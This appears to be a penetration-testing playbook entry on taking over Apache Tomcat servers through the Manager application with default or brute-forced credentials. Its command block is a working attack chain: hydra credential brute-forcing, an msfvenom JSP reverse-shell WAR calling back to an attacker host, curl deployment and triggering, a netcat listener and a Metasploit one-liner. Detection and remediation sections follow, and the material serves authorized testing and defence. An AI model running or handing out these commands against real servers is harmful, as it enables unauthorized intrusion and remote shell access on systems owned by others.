---
id: IA-TOMCAT-WAR-DEPLOY
title: "Apache Tomcat Manager Authenticated WAR Deploy RCE"
category: initial-access
attack: ["T1190", "T1505.003", "T1078.001"]
platforms: ["web", "linux", "windows", "network"]
tags: ["tomcat", "webshell", "java", "rce"]
tools: ["curl", "msfvenom", "metasploit", "hydra", "nmap"]
risk: high
---
# Apache Tomcat Manager Authenticated WAR Deploy RCE

> **ATT&CK:** T1190, T1505.003, T1078.001 · **Category:** Initial Access · **Platforms:** web, linux, windows, network · **OPSEC risk:** high

## Overview

Apache Tomcat ships a Manager application (/manager/html, /manager/text) that, when reachable and protected only by default or weak credentials (e.g. tomcat/tomcat, admin/admin, role 'manager-script'), lets an authenticated user upload and deploy an arbitrary WAR file. The deployed WAR runs as the Tomcat service account, giving reliable remote command execution. This is one of the most common foothold paths against exposed Java application servers.

## Commands

```bash
# Confirm Manager access and list deployed contexts. Try default pairs (tomcat/tomcat, admin/admin, tomcat/s3cret) and the manager-script role, which the text API requires.
curl -su <USER>:<PASS> "http://<TARGET>:8080/manager/text/list"
# Brute-force weak Manager credentials against HTTP Basic auth. Keep lists small and rate-limited; account lockout and noise are real concerns.
hydra -L users.txt -P pass.txt -s 8080 -f <TARGET> http-get /manager/html
# Build a JSP reverse-shell WAR. For a non-interactive assessment prefer a benign command-exec JSP to minimise impact.
msfvenom -p java/jsp_shell_reverse_tcp LHOST=<LHOST> LPORT=<LPORT> -f war -o shell.war
# Deploy the WAR via the text API at the chosen context path. Expect 'OK - Deployed application'.
curl -su <USER>:<PASS> -T shell.war "http://<TARGET>:8080/manager/text/deploy?path=/<CONTEXT>&update=true"
# Trigger the payload (start 'nc -lvnp <LPORT>' first for the reverse shell).
curl "http://<TARGET>:8080/<CONTEXT>/"
# Automated equivalent that handles upload, trigger and cleanup.
msfconsole -q -x "use exploit/multi/http/tomcat_mgr_upload; set RHOSTS <TARGET>; set RPORT 8080; set HttpUsername <USER>; set HttpPassword <PASS>; set LHOST <LHOST>; run"
# Remove the uploaded context when finished (required cleanup for authorized engagements).
curl -su <USER>:<PASS> "http://<TARGET>:8080/manager/text/undeploy?path=/<CONTEXT>"
```

## Detection & OPSEC

The WAR PUT/POST to /manager/text/deploy (or the HTML upload form) and the subsequent GET to the new context are recorded in Tomcat's localhost_access_log with the attacker source IP, and the deployment is logged in catalina.out ('Deploying web application archive'). Repeated 401s from credential brute-forcing stand out in access logs. Network IDS/WAF rules frequently flag msfvenom JSP shell signatures and requests to /manager with non-standard User-Agents. This technique is high-signal and noisy: assume the upload and callback are logged. Blue-team sources: Tomcat access/catalina logs, EDR on the java process spawning child shells, and egress monitoring for the reverse connection.

## Remediation

Remove the Manager/Host-Manager apps from production hosts, or restrict them with Tomcat's RemoteAddrValve to management subnets only. Replace all default accounts in conf/tomcat-users.xml with strong, unique credentials and grant the minimum roles. Bind the connector to localhost or place it behind an authenticated reverse proxy, and never expose 8080/8443 Manager endpoints to the internet. Run Tomcat as an unprivileged, sandboxed service account and keep it patched. Monitor for unexpected WAR deployments and alert on the java process spawning shells.

## References

- https://attack.mitre.org/techniques/T1190/
- https://book.hacktricks.xyz/network-services-pentesting/pentesting-web/tomcat
- https://attack.mitre.org/techniques/T1505/003/

